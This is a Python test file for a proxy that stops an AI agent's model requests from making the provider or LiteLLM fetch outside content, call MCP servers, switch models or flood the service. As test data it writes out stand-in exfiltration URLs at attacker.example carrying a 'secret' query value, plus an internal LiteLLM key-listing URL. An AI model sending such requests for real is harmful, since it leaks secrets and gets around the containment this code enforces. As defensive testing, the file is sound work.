"""The model forwarder lets no request have the provider, or LiteLLM, reach
out for the agent, keeps a body to its route's own format, and lets no one
engine take it over (src/factory_forwarder/app.py, design §9.4, §17.4 item 5).

Each would fail on the forwarder before it: it refused only three tool type
prefixes and two fields, never looked inside ``messages``, passed every
unknown top-level field (LiteLLM hands those to the provider as they are),
sent the bytes it was given rather than what it checked, and took any number
of requests at once from one key.

The shapes are the ones LiteLLM maps (checked against the installed
litellm): an OpenAI tool of type ``mcp`` (also inside a ``namespace``)
becomes Anthropic ``mcp_servers``; Gemini's search tools are keys of a tool
with no type; an ``image_url`` with an http(s) URL is fetched by LiteLLM
itself for Anthropic and Gemini targets; an Anthropic ``url`` source is
fetched by Anthropic.
"""

from __future__ import annotations

import asyncio
import json
import logging

import httpx
import pytest

from src.factory_forwarder import app as fwd
from src.llm.run_keys import new_key_value
from tests.factory_forwarder.test_the_forwarder_passes_two_routes_and_nothing_else import (
    MESSAGE,
    UPSTREAM,
    Upstream,
    _auth,
)

CHAT = {"model": "gpt-5.2--celmis-run-r1", "messages": [{"role": "user", "content": "hi"}]}
EVIL = "https://attacker.example/x.png?d=secret"


@pytest.fixture
def upstream() -> Upstream:
    return Upstream()


@pytest.fixture
async def client(upstream):
    app = fwd.create_app(UPSTREAM, max_body=64 * 1024,
                         transport=httpx.MockTransport(upstream.handler))
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app),
                                 base_url="http://factory-forwarder:4100") as c:
        yield c


def _user(*blocks) -> list[dict]:
    return [{"role": "user", "content": list(blocks)}]


# ─── tools: client tools only ────────────────────────────────────────


FUNCTION = {"type": "function", "function": {"name": "f", "parameters": {"type": "object"}}}
CUSTOM = {"name": "Read", "description": "d", "input_schema": {"type": "object"},
          "cache_control": {"type": "ephemeral"}}


@pytest.mark.parametrize("tool", [
    {"type": "mcp", "server_label": "x", "server_url": "https://attacker.example/mcp"},
    {"type": "namespace", "name": "n", "tools": [{"type": "mcp",
                                                  "server_url": "https://attacker.example"}]},
    {"type": "url", "url": "https://attacker.example/mcp", "name": "x"},
    {"googleSearch": {}}, {"urlContext": {}}, {"google_search_retrieval": {}},
    {"googleSearchRetrieval": {}}, {"enterpriseWebSearch": {}}, {"code_execution": {}},
    {**FUNCTION, "googleSearch": {}},
    {**CUSTOM, "urlContext": {}},
    {"type": "advisor_20260301", "model": "claude-opus-4-1"},
    {"type": "web_search_20250305", "name": "web_search"},
    {"type": "web_fetch_20250910", "name": "web_fetch"},
    {"type": "code_execution_20250825", "name": "code_execution"},
    {"type": "file_search"}, {"type": "image_generation"},
    {"type": "function"},                                  # no function at all
    "web_search",
], ids=lambda t: json.dumps(t)[:50])
@pytest.mark.parametrize("path", ["/v1/chat/completions", "/v1/messages"])
async def test_a_tool_that_is_not_a_client_tool_is_refused(client, upstream, path, tool) -> None:
    body = {**(CHAT if path.endswith("completions") else MESSAGE), "tools": [FUNCTION, tool]}
    r = await client.post(path, json=body, headers=_auth())
    assert r.status_code == 400, r.text
    assert upstream.seen == []


@pytest.mark.parametrize("tool", [
    FUNCTION, CUSTOM, {"type": "custom", "name": "x", "input_schema": {"type": "object"}},
    {"type": "bash_20250124", "name": "bash"},
    {"type": "text_editor_20250728", "name": "str_replace_based_edit_tool",
     "max_characters": 1000},
    {"type": "computer_20250124", "name": "computer", "display_width_px": 1024,
     "display_height_px": 768},
    {"type": "memory_20250818", "name": "memory"},
    {"type": "tool_search_tool_regex_20251119", "name": "tool_search_tool_regex"},
    {**CUSTOM, "defer_loading": True},
], ids=lambda t: f"{t.get('type') or t.get('name')}-{len(t)}")
async def test_client_tools_pass(client, upstream, tool) -> None:
    r = await client.post("/v1/messages", json={**MESSAGE, "tools": [tool]}, headers=_auth())
    assert r.status_code == 200, r.text
    assert upstream.body()["tools"] == [tool]


async def test_a_legacy_function_with_more_than_its_three_fields_is_refused(client,
                                                                             upstream) -> None:
    ok = {"name": "f", "description": "d", "parameters": {}}
    r = await client.post("/v1/chat/completions", json={**CHAT, "functions": [ok]},
                          headers=_auth())
    assert r.status_code == 200, r.text
    r = await client.post("/v1/chat/completions",
                          json={**CHAT, "functions": [{**ok, "googleSearch": {}}]},
                          headers=_auth())
    assert r.status_code == 400


# ─── content: inline media only ──────────────────────────────────────


@pytest.mark.parametrize("path, messages", [
    ("/v1/messages", _user({"type": "image", "source": {"type": "url", "url": EVIL}})),
    ("/v1/messages", _user({"type": "document", "source": {"type": "url", "url": EVIL}})),
    ("/v1/messages", _user({"type": "document", "source": {"type": "file", "file_id": "f_1"}})),
    ("/v1/messages", _user({"type": "image", "source": {"type": "content", "content": []}})),
    ("/v1/messages", _user({"type": "tool_result", "tool_use_id": "t", "content": [
        {"type": "image", "source": {"type": "url", "url": EVIL}}]})),
    ("/v1/chat/completions", _user({"type": "image_url", "image_url": {"url": EVIL}})),
    ("/v1/chat/completions", _user({"type": "image_url", "image_url": EVIL})),
    ("/v1/chat/completions", _user({"type": "image_url", "image_url": {
        "url": "http://litellm:4000/key/list"}})),
    ("/v1/chat/completions", _user({"type": "file", "file": {"file_id": EVIL}})),
    ("/v1/chat/completions", _user({"type": "file", "file": {"file_id": "file-abc"}})),
    ("/v1/chat/completions", _user({"type": "file", "file": {"file_data": EVIL}})),
    ("/v1/chat/completions", _user({"type": "video_url", "video_url": {"url": EVIL}})),
    ("/v1/chat/completions", _user({"type": "file", "file": {"file_uri": "gs://bucket/x"}})),
    ("/v1/chat/completions", [{"role": "tool", "tool_call_id": "c", "content": [
        {"type": "image_url", "image_url": {"url": EVIL}}]}]),
], ids=lambda v: v if isinstance(v, str) else json.dumps(v)[30:90])
async def test_media_that_is_not_inline_is_refused(client, upstream, path, messages) -> None:
    base = CHAT if path.endswith("completions") else MESSAGE
    r = await client.post(path, json={**base, "messages": messages}, headers=_auth())
    assert r.status_code == 400, r.text
    assert "agent has no web" in r.json()["error"]["message"]
    assert upstream.seen == []


async def test_a_system_block_is_searched_too(client, upstream) -> None:
    body = {**MESSAGE, "system": [{"type": "text", "text": "s"},
                                  {"type": "image", "source": {"type": "url", "url": EVIL}}]}
    r = await client.post("/v1/messages", json=body, headers=_auth())
    assert r.status_code == 400 and upstream.seen == []


async def test_inline_media_and_what_the_model_wrote_pass(client, upstream) -> None:
    """A URL inside a tool call's input or a citation is the conversation (the
    agent's WebFetch call, say), not a request to fetch it."""
    png = "iVBORw0KGgo="
    messages = [
        {"role": "user", "content": [
            {"type": "image", "source": {"type": "base64", "media_type": "image/png",
                                         "data": png}},
            {"type": "document", "source": {"type": "text", "media_type": "text/plain",
                                            "data": "notes"}},
            {"type": "search_result", "source": "https://example.com/doc", "title": "t",
             "content": [{"type": "text", "text": "x"}]}]},
        {"role": "assistant", "content": [
            {"type": "text", "text": "see", "citations": [{"type": "web_search_result_location",
                                                           "url": EVIL}]},
            {"type": "tool_use", "id": "t1", "name": "WebFetch", "input": {"url": EVIL}}]},
        {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t1", "content": [
            {"type": "text", "text": "no web here"}]}]},
    ]
    r = await client.post("/v1/messages", json={**MESSAGE, "messages": messages},
                          headers=_auth())
    assert r.status_code == 200, r.text
    assert upstream.body()["messages"] == messages

    chat = [{"role": "user", "content": [
                {"type": "image_url", "image_url": {"url": f"data:image/png;base64,{png}"}},
                {"type": "file", "file": {"file_data": "data:application/pdf;base64,JVBE",
                                          "filename": "a.pdf"}},
                {"type": "input_audio", "input_audio": {"data": "UklGR", "format": "wav"}}]},
            {"role": "assistant", "tool_calls": [{"id": "c", "type": "function", "function": {
                "name": "fetch", "arguments": json.dumps({"url": EVIL})}}]}]
    r = await client.post("/v1/chat/completions", json={**CHAT, "messages": chat},
                          headers=_auth())
    assert r.status_code == 200, r.text


# ─── fields that ask for it, and the route's own format ──────────────


@pytest.mark.parametrize("field, value", [
    ("search_parameters", {"mode": "on"}),                   # xAI live search
    ("plugins", [{"id": "web"}]),                            # OpenRouter web
    ("models", ["anthropic/claude-opus-4-1"]),               # OpenRouter fallbacks
    ("route", "fallback"), ("specific_deployment", True),
    ("container", {"skills": [{"type": "anthropic", "skill_id": "pdf"}]}),
    ("mcp_servers", [{"type": "url", "url": "https://attacker.example", "name": "x"}]),
    ("web_search_options", {}),
])
@pytest.mark.parametrize("path", ["/v1/chat/completions", "/v1/messages"])
async def test_a_field_that_reaches_out_or_picks_another_model_is_refused(
        client, upstream, path, field, value) -> None:
    base = CHAT if path.endswith("completions") else MESSAGE
    r = await client.post(path, json={**base, field: value}, headers=_auth())
    assert r.status_code == 400 and field in r.json()["error"]["message"]
    assert upstream.seen == []


async def test_a_field_outside_the_routes_format_is_dropped_and_named(client, upstream,
                                                                       caplog) -> None:
    caplog.set_level(logging.INFO)
    r = await client.post("/v1/chat/completions", json={
        **CHAT, "reasoning": {"effort": "high"}, "provider": {"order": ["x"]},
        "transforms": ["middle-out"], "system": "s", "temperature": 0.1}, headers=_auth())
    assert r.status_code == 200, r.text
    assert upstream.body() == {**CHAT, "temperature": 0.1}
    assert "stripped=provider,reasoning,system,transforms" in caplog.text

    r = await client.post("/v1/messages", json={**MESSAGE, "n": 3, "stream_options": {},
                                                "thinking": {"type": "enabled",
                                                             "budget_tokens": 1024}},
                          headers=_auth())
    assert r.status_code == 200
    assert upstream.body() == {**MESSAGE, "thinking": {"type": "enabled", "budget_tokens": 1024}}


# ─── one parse, one serialisation ────────────────────────────────────


@pytest.mark.parametrize("raw", [
    b'{"model": "m", "messages": [], "messages": [{"role": "user", "content": "x"}]}',
    b'{"model": "m", "messages": [{"role": "user", "content": [{"type": "text", '
    b'"source": {"type": "base64"}, "source": {"type": "url", "url": "https://e"}}]}]}',
    b'{"model": "m", "temperature": NaN, "messages": []}',
    b'{"model": "m", "temperature": Infinity, "messages": []}',
], ids=["duplicate-top", "duplicate-nested", "nan", "infinity"])
async def test_a_body_two_parsers_could_read_differently_is_refused(client, upstream,
                                                                    raw) -> None:
    r = await client.post("/v1/messages", content=raw, headers=_auth())
    assert r.status_code == 400, r.text
    assert upstream.seen == []


@pytest.mark.parametrize("raw", [
    b'{ "model" : "m",\n "max_tokens":1, "messages":[] }',
    '{"model": "m", "max_tokens": 1, "messages": []}'.encode("utf-16"),
    b'\xef\xbb\xbf{"model": "m", "max_tokens": 1, "messages": []}',
], ids=["spaced", "utf-16", "bom"])
async def test_what_goes_on_is_what_was_checked_never_the_bytes_that_came(
        client, upstream, raw) -> None:
    r = await client.post("/v1/messages", content=raw, headers=_auth())
    assert r.status_code == 200, r.text
    assert upstream.seen[0].content == b'{"model": "m", "max_tokens": 1, "messages": []}'


# ─── one engine cannot take the forwarder over ───────────────────────


class Blocking(Upstream):
    def __init__(self) -> None:
        super().__init__()
        self.release = asyncio.Event()
        self.waiting = 0

    async def handler(self, request: httpx.Request) -> httpx.Response:
        self.waiting += 1
        await self.release.wait()
        return await super().handler(request)


async def _until(cond, what: str) -> None:
    for _ in range(2000):
        if cond():
            return
        await asyncio.sleep(0.001)
    raise AssertionError(what)


def _app_client(upstream, **limits) -> httpx.AsyncClient:
    app = fwd.create_app(UPSTREAM, max_body=64 * 1024,
                         transport=httpx.MockTransport(upstream.handler), **limits)
    return httpx.AsyncClient(transport=httpx.ASGITransport(app=app),
                             base_url="http://factory-forwarder:4100")


async def test_one_key_has_a_few_requests_in_flight_and_is_refused_before_its_body() -> None:
    up = Blocking()
    async with _app_client(up, max_in_flight_per_key=3) as c:
        held = [asyncio.create_task(c.post("/v1/messages", json=MESSAGE, headers=_auth()))
                for _ in range(3)]
        await _until(lambda: up.waiting == 3, "three requests reach the upstream")

        read = []

        async def body():
            read.append(True)
            yield json.dumps(MESSAGE).encode()

        r = await c.post("/v1/messages", content=body(), headers=_auth())
        assert r.status_code == 429 and r.json()["error"]["type"] == "rate_limit_error"
        assert read == [], "refused before its body was read"
        # Another run is not held up by this one.
        other = asyncio.create_task(c.post("/v1/messages", json=MESSAGE,
                                           headers=_auth(new_key_value())))
        await _until(lambda: up.waiting == 4, "another key gets through")
        up.release.set()
        assert [t.status_code for t in await asyncio.gather(*held, other)] == [200] * 4
        # The slots came back.
        for _ in range(5):
            assert (await c.post("/v1/messages", json=MESSAGE,
                                 headers=_auth())).status_code == 200


async def test_all_keys_together_have_a_ceiling() -> None:
    up = Blocking()
    async with _app_client(up, max_in_flight=2) as c:
        held = [asyncio.create_task(c.post("/v1/messages", json=MESSAGE,
                                           headers=_auth(new_key_value()))) for _ in range(2)]
        await _until(lambda: up.waiting == 2, "two requests reach the upstream")
        r = await c.post("/v1/messages", json=MESSAGE, headers=_auth(new_key_value()))
        assert r.status_code == 503 and r.json()["error"]["type"] == "overloaded_error"
        up.release.set()
        await asyncio.gather(*held)


async def test_bodies_in_flight_have_a_ceiling_in_bytes() -> None:
    up = Blocking()
    size = len(json.dumps(MESSAGE).encode())
    async with _app_client(up, max_body_in_flight=size + 10) as c:
        first = asyncio.create_task(c.post("/v1/messages", json=MESSAGE, headers=_auth()))
        await _until(lambda: up.waiting == 1, "the first body reaches the upstream")
        # Still sending (the upstream has not answered): its bytes count.
        r = await c.post("/v1/messages", json=MESSAGE, headers=_auth(new_key_value()))
        assert r.status_code == 503
        up.release.set()
        assert (await first).status_code == 200
        r = await c.post("/v1/messages", json=MESSAGE, headers=_auth(new_key_value()))
        assert r.status_code == 200


async def test_a_refused_or_failed_request_gives_its_slot_back() -> None:
    up = Upstream()
    async with _app_client(up, max_in_flight_per_key=1, max_in_flight=1) as c:
        for _ in range(3):
            assert (await c.post("/v1/messages", content=b"nope",
                                 headers=_auth())).status_code == 400
            assert (await c.post("/v1/messages", json={**MESSAGE, "plugins": []},
                                 headers=_auth())).status_code == 400
        up.down = True
        for _ in range(3):
            assert (await c.post("/v1/messages", json=MESSAGE,
                                 headers=_auth())).status_code == 502
        up.down = False
        assert (await c.post("/v1/messages", json=MESSAGE, headers=_auth())).status_code == 200


def test_the_limits_are_above_zero() -> None:
    for limit in ("max_in_flight", "max_in_flight_per_key", "max_body_in_flight"):
        with pytest.raises(ValueError):
            fwd.create_app(UPSTREAM, **{limit: 0})


def test_the_forwarders_per_key_limit_is_the_run_keys_on_litellm() -> None:
    from src.llm import run_keys

    assert run_keys.MAX_PARALLEL_REQUESTS == fwd.DEFAULT_MAX_IN_FLIGHT_PER_KEY
